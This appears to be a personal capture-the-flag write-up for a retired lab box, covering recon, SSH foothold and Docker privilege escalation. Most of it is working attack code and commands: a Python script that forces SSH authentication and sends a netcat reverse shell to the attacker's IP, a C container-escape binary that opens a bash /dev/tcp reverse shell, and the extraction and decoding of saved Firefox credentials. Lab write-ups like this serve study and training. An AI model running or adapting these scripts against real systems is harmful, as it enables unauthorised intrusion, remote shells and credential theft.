# Box: DoubleTake
- Retired: yes
- OS: Linux
- Target IP: 10.129.248.123
- Attacker IP: 10.10.14.136
- Date tested: 28 Dec 2026

## Recon
$nmap 10.129.248.123 -sV -sC
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 10.6 (protocol 2.0)
80/tcp open http nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_ Basic realm=Zentara
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
(/home/ChromeHearts/nmap.png)

ssh is running on version 10.6 which is vulnerable to CVE-2026-123158

## Foothold

make the payload:
#!/usr/bin/env python3
import paramiko
import sys
import time

host = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
pw = "A" * 300
t = paramiko.Transport((host, 22))
t.start_client(timeout=10)

for i in range(1, 7):
        try:
                t.auth_password("alpine", pw)
                print(f"[+] attempt {i}: authenticated")
                break
        except paramiko.AuthenticationException:
                print(f"[-] attempt {i}: denied")

if not t.is_authenticated():
        print("[-] failed")
        sys.exit(1)
rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch = t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")

set up a listener
$nc -lvnp 9001

$python3 payload1.py 10.129.248.123 10.10.14.136 9001

gained access to a docker container

$find ~ -name logins.json
	/home/alpine/.mozilla/firefox/zentara.default/logins.json

$cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
	{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}

decrypt the username and password using cyberchef
-username : bob
-password : CorrectHorseBatteryStaple

login to ssh and the website
website : /home/ChromeHearts/zentara.png

user flag is in user.txt and can be found automatically

## Privilege escalation

docker is running on version 29.5.0 which is vulnerable to CVE-2026-41567

Make the payload : 
#include <stdio.h>$
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
        mount("proc", "/proc", "proc", 0, NULL);
        chroot("/proc/1/root");
        chdir("/");
        execl("/bin/bash", "bash", "-c",
              "bash -i >& /dev/tcp/10.10.14.136/4444 0>&1", NULL);
        return 1;
}

compile it
$gcc -static -o xz xz.c

move it to /pkg/usr/bin/xz
$cp xz /pkg/usr/bin/xz

encrypt the payload
$cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..

send to web via curl because cannot upload to website dues to expired api token
$curl -u bob:CorrectHorseBatteryStaple -F 'archive=@plant.tar' -F 'workspace=/' http://10.129.248.123/deploy

$echo x > t && tar cf - t | xz > trigger.tar.xz

set up listener
$nc -lvnp 4444

trigger payload
$curl -u bob:CorrectHorseBatteryStaple -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy

gained access to root
$cat /root/root.txt
to view the root flag

## Screenshots
/home/ChromeHearts/nmap.png
/home/ChromeHearts/zentara.png

## Other observations
CVE-2026-123158
CVE-2026-41567
